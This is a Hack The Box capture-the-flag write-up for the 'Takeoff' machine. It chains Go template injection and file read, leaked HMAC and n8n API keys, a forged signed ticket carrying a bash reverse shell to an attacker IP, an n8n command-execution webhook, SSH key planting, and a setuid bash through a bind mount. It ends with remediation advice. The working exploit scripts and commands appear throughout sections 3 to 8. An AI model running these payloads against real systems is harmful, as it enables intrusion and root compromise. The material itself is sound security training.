# HTB Takeoff — Writeup

## Overview

- **Machine:** Takeoff
- **Target:** `10.129.87.32`
- **Difficulty path:** Web application → `www-data` → n8n container root → `kpark` → host root
- **Main weaknesses:**
  - Go server-side template injection (SSTI) in trip notes
  - Arbitrary file-read methods exposed to the template context
  - Secrets stored in the web process environment
  - A command embedded in signed ticket data and executed during check-in
  - An exposed n8n API key and unrestricted Execute Command node
  - A writable host home directory bind-mounted as container `/root`
  - A bind mount that honors setuid binaries created by container root

## Flags

- **User:** `d7b11236fa3327390ada4716e285abf7`
- **Root:** `1bcd198a6166dea0b2dbe4ca4fd72a90`

The PNR, ticket token, account values, and listener address below are from this run. They should be replaced with the corresponding values on a fresh instance.

## Attack path summary

```text
Trip-notes Go SSTI
  → arbitrary file read as www-data
  → /proc/self/environ leaks ticket HMAC key and n8n API key
  → forge signed QR NotifyCmd
  → reverse shell as www-data
  → n8n Execute Command workflow as container root
  → writable /root bind mount maps to host /home/kpark
  → SSH access as kpark and user flag
  → setuid root bash through the same bind mount
  → host root and root flag
```

## 1. Enumeration

A full TCP scan identified the externally accessible services:

```bash
nmap -sC -sV -p- --min-rate 1000 10.129.87.32
```

The relevant results were:

```text
22/tcp open  ssh
80/tcp open  http
```

The HTTP service hosts an **HTB Airways** booking application. Later enumeration from the target showed these loopback-only services:

```text
127.0.0.1:3000  Go booking application
127.0.0.1:3306  MySQL
127.0.0.1:5678  n8n
```

## 2. Creating a booking

Registration and login are available without an invitation. For this run, I created:

```text
Email:    tester1102@example.com
Password: Password123!
PNR:      H7PHYK
```

After selecting a flight, seat, and passenger, I completed the booking and saved the authenticated session in `cookies.txt`.

The trip page exposes two important endpoints:

```text
POST /tickets/H7PHYK/notes
GET  /tickets/H7PHYK/download
```

The notes form explicitly states that the notes appear on the downloaded ticket, making the PDF generator a useful injection sink.

## 3. Go SSTI in trip notes

Shell-style command substitutions in notes were rendered literally, so I tested Go template expressions instead:

```gotemplate
SSTI {{printf "%s" "TEST"}} {{.}}
```

`TEST` was evaluated and inserted into the generated PDF, confirming SSTI. Dumping the context with:

```gotemplate
{{printf "%#v" .}}
```

identified it as:

```text
handlers.notesCtx{
    Request: *http.Request,
    User:    *models.User,
}
```

Although Go's standard template functions do not directly execute commands, the custom context exposed file-related methods. These payloads confirmed arbitrary file read:

```gotemplate
{{.File "/etc/passwd"}}
{{.Attachment "/etc/passwd" "passwd"}}
```

To read the web process environment, save the following note and download the ticket:

```bash
curl -sS -b cookies.txt \
  -X POST http://10.129.87.32/tickets/H7PHYK/notes \
  --data-urlencode 'notes={{.File "/proc/self/environ"}}'

curl -sS -b cookies.txt \
  http://10.129.87.32/tickets/H7PHYK/download \
  -o ticket.pdf
```

The PDF can be inspected with `pdftotext` or another PDF text extractor:

```bash
pdftotext ticket.pdf -
```

The disclosed environment contained two critical secrets:

```text
TICKET_VALIDATION_TOKEN=JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR
N8N_API_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIwNzU4NzZmZS05ZDVjLTRlYzMtOWZmZS1lMTE1OWJiNzkwZWEiLCJpc3MiOiJuOG4iLCJhdWQiOiJwdWJsaWMtYXBpIiwianRpIjoiYTRhZjI4MDQtNjlhYS00NzRkLWEyMTYtMDk5ZTRmZWJkZGJmIiwiaWF0IjoxNzg4MTk1NzEzfQ.RwDUTt7IRDTD9xjc944ioBnth2fupQtsimazdzLzAOo
```

## 4. Understanding the signed QR payload

The check-in page contains a base64-encoded `qr_data` form value. Decoding it reveals a Go gob value named `gob.VerifyTicketAuthenticity`, followed by a 32-byte signature. The gob data wraps JSON similar to:

```json
{
  "PNR": "H7PHYK",
  "Token": "2ffaa8bed70c816882a925fa73b44cd4",
  "Seat": "11A",
  "Passenger": "Test User",
  "NotifyCmd": "check-in-notify --pnr H7PHYK --email tester1102@example.com"
}
```

The dangerous field is `NotifyCmd`: check-in executes it as a shell command. Editing it without changing the signature produces an HMAC verification error.

The leaked `TICKET_VALIDATION_TOKEN` is the HMAC-SHA256 key. The signed message is the **entire raw gob byte sequence**, excluding only the final 32-byte signature. This can be verified offline:

```python
import base64
import hashlib
import hmac

blob = base64.b64decode(open("qr.b64", "rb").read())
raw, actual_signature = blob[:-32], blob[-32:]
key = b"JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR"

calculated = hmac.new(key, raw, hashlib.sha256).digest()
print(hmac.compare_digest(calculated, actual_signature))  # True
```

## 5. Forging `NotifyCmd` and obtaining a shell

To preserve all gob string and message lengths, replace the original command with a payload of equal length, padding it with spaces. Then calculate a fresh HMAC over the modified gob bytes and append it.

Start a listener on the attacking machine:

```bash
nc -lvnp 4445
```

The following script resets the test ticket, replaces `NotifyCmd`, signs the forged value, and submits it:

```python
import base64
import hashlib
import hmac
import urllib.error
import urllib.parse
import urllib.request

base = "http://10.129.87.32"
cookie = open("cookies.txt").read().split("session_token\t")[1].strip()
key = b"JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR"

blob = base64.b64decode(open("qr.b64", "rb").read())
raw = blob[:-32]

old = b"check-in-notify --pnr H7PHYK --email tester1102@example.com"
command = b"bash -c 'bash -i >& /dev/tcp/10.10.15.111/4445 0>&1'"

assert len(command) <= len(old), (len(command), len(old))
replacement = command + b" " * (len(old) - len(command))

forged = raw.replace(old, replacement)
assert forged != raw, "Original NotifyCmd was not found"
forged += hmac.new(key, forged, hashlib.sha256).digest()

headers = {"Cookie": "session_token=" + cookie}
reset = urllib.request.Request(
    base + "/api/check-in/reset/2ffaa8bed70c816882a925fa73b44cd4",
    data=b"",
    headers=headers,
)
urllib.request.urlopen(reset).read()

body = urllib.parse.urlencode({
    "qr_data": base64.b64encode(forged).decode(),
    "gate": "WEB",
}).encode()
request = urllib.request.Request(
    base + "/api/check-in",
    data=body,
    headers=headers,
)

try:
    response = urllib.request.urlopen(request, timeout=10)
    print(response.status, response.url)
except urllib.error.HTTPError as error:
    print(error.code, error.read().decode())
except Exception as error:
    print(type(error).__name__, error)
```

The listener receives a shell as:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The important point is that the signature was cryptographically valid; no HMAC bypass was necessary because the SSTI disclosed its key.

## 6. n8n API to container-root command execution

From the `www-data` shell, n8n is reachable on loopback:

```bash
curl -sS \
  -H "X-N8N-API-KEY: $N8N_API_KEY" \
  http://127.0.0.1:5678/api/v1/workflows
```

Export the key recovered from the environment:

```bash
export N8N_API_KEY='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIwNzU4NzZmZS05ZDVjLTRlYzMtOWZmZS1lMTE1OWJiNzkwZWEiLCJpc3MiOiJuOG4iLCJhdWQiOiJwdWJsaWMtYXBpIiwianRpIjoiYTRhZjI4MDQtNjlhYS00NzRkLWEyMTYtMDk5ZTRmZWJkZGJmIiwiaWF0IjoxNzg4MTk1NzEzfQ.RwDUTt7IRDTD9xjc944ioBnth2fupQtsimazdzLzAOo'
```

Create a workflow with a webhook and an Execute Command node. The command expression takes its value directly from the webhook's JSON body:

```bash
cat > /tmp/execwf.json <<'JSON'
{
  "name": "Temporary Dynamic Command",
  "nodes": [
    {
      "parameters": {
        "httpMethod": "POST",
        "path": "takeoff-exec",
        "responseMode": "lastNode"
      },
      "id": "wh",
      "name": "Webhook",
      "type": "n8n-nodes-base.webhook",
      "typeVersion": 2,
      "position": [0, 0],
      "webhookId": "takeoff-exec"
    },
    {
      "parameters": {
        "command": "={{$json.body.cmd}}"
      },
      "id": "cmd",
      "name": "Execute Command",
      "type": "n8n-nodes-base.executeCommand",
      "typeVersion": 1,
      "position": [240, 0]
    }
  ],
  "connections": {
    "Webhook": {
      "main": [[
        {
          "node": "Execute Command",
          "type": "main",
          "index": 0
        }
      ]]
    }
  },
  "settings": {}
}
JSON

curl -sS \
  -H "X-N8N-API-KEY: $N8N_API_KEY" \
  -H 'Content-Type: application/json' \
  -d @/tmp/execwf.json \
  http://127.0.0.1:5678/api/v1/workflows \
  > /tmp/execwf-response.json

EXECID=$(python3 -c 'import json; print(json.load(open("/tmp/execwf-response.json"))["id"])')

curl -sS \
  -X POST \
  -H "X-N8N-API-KEY: $N8N_API_KEY" \
  "http://127.0.0.1:5678/api/v1/workflows/$EXECID/activate"
```

Commands can now be executed through the webhook:

```bash
curl -sS \
  -X POST \
  -H 'Content-Type: application/json' \
  -d '{"cmd":"id"}' \
  http://127.0.0.1:5678/webhook/takeoff-exec
```

Response:

```json
{
  "exitCode": 0,
  "stderr": "",
  "stdout": "uid=0(root) gid=0(root) groups=0(root)\n"
}
```

This is root inside the n8n container, not yet root on the host.

## 7. Bind-mounted home directory and user flag

Filesystem inspection shows that container `/root` is a writable bind mount of the host directory `/home/kpark`. Consequently, a file written as `/root/user.txt` in the container is the same file as `/home/kpark/user.txt` on the host.

The user flag is readable directly from the container:

```bash
curl -sS \
  -X POST \
  -H 'Content-Type: application/json' \
  -d '{"cmd":"cat /root/user.txt"}' \
  http://127.0.0.1:5678/webhook/takeoff-exec
```

Result:

```text
d7b11236fa3327390ada4716e285abf7
```

For convenient host access, generate an SSH key locally:

```bash
ssh-keygen -t ed25519 -f takeoff-kpark -N ''
```

Then, through the n8n command webhook, install the public key in the bind-mounted home:

```bash
mkdir -p /root/.ssh
printf '%s\n' 'ssh-ed25519 AAAA...replace-with-generated-public-key...' \
  > /root/.ssh/authorized_keys
chown -R 1001:1001 /root/.ssh
chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys
```

The numeric owner is important: UID and GID `1001` map to `kpark` on the host. SSH into the host:

```bash
ssh -i takeoff-kpark \
  -o IdentitiesOnly=yes \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  kpark@10.129.87.32
```

Verification:

```bash
id
cat /home/kpark/user.txt
```

```text
uid=1001(kpark) gid=1001(kpark) groups=1001(kpark)
d7b11236fa3327390ada4716e285abf7
```

## 8. Host root through a setuid binary on the bind mount

No sudo password, additional credential theft, or kernel exploit is required. The same mount provides a direct privilege-escalation primitive:

1. `kpark` copies the host's `/bin/bash` into the mounted home directory.
2. Container root changes that same file's owner to UID/GID `0` and sets its setuid bit.
3. On the host, `kpark` executes the file with Bash's `-p` option, which preserves the effective root UID.

First, on the host as `kpark`:

```bash
cp /bin/bash /home/kpark/.takeoff-rootbash
```

Then run this through the n8n webhook:

```bash
curl -sS \
  -X POST \
  -H 'Content-Type: application/json' \
  -d '{"cmd":"chown 0:0 /root/.takeoff-rootbash && chmod 4755 /root/.takeoff-rootbash"}' \
  http://127.0.0.1:5678/webhook/takeoff-exec
```

The host now sees:

```text
-rwsr-xr-x 1 root root 1298416 ... /home/kpark/.takeoff-rootbash
```

Execute it as `kpark`, preserving privileges:

```bash
/home/kpark/.takeoff-rootbash -p -c 'id; cat /root/root.txt'
```

Result:

```text
uid=1001(kpark) gid=1001(kpark) euid=0(root) groups=1001(kpark)
1bcd198a6166dea0b2dbe4ca4fd72a90
```

For an interactive host-root shell:

```bash
/home/kpark/.takeoff-rootbash -p
```

The container itself is not privileged and does not need `CAP_SYS_ADMIN` on the host. The escalation works because UID `0`, file ownership, and permission bits are shared through the bind mount, and the host mount does not disable setuid execution.

## 9. Remediation

- **Do not parse user notes as templates.** Insert notes as data into an already parsed template, with output escaping enabled.
- **Remove file-read methods from template contexts.** Expose only the minimum immutable data required for rendering.
- **Do not place signing or API keys in a readable process environment.** Use a properly permissioned secret store and rotate the exposed keys.
- **Do not execute shell commands stored in ticket data.** Call a fixed helper with strict argument passing and an allowlist of operations; never use `sh -c` with user-controlled strings.
- **Restrict n8n administration.** Protect API keys, avoid exposing workflow creation to untrusted users, and disable Execute Command nodes where they are unnecessary.
- **Run n8n as an unprivileged user.** Container root substantially increases the impact of workflow execution.
- **Avoid writable host-home bind mounts.** If a mount is unavoidable, make it read-only and apply `nosuid`, `nodev`, and `noexec` as appropriate.
- **Treat container root as a host security boundary concern.** Writable shared filesystems can carry host UID/GID ownership and setuid/setgid bits across the container boundary.

## 10. Cleanup

After verifying both flags, I removed:

- All temporary n8n workflows created during exploitation
- The SSTI payload from the test booking's notes
- `/home/kpark/.takeoff-rootbash`
- The generated `/home/kpark/.ssh/authorized_keys` entry

The original n8n workflows were left intact.
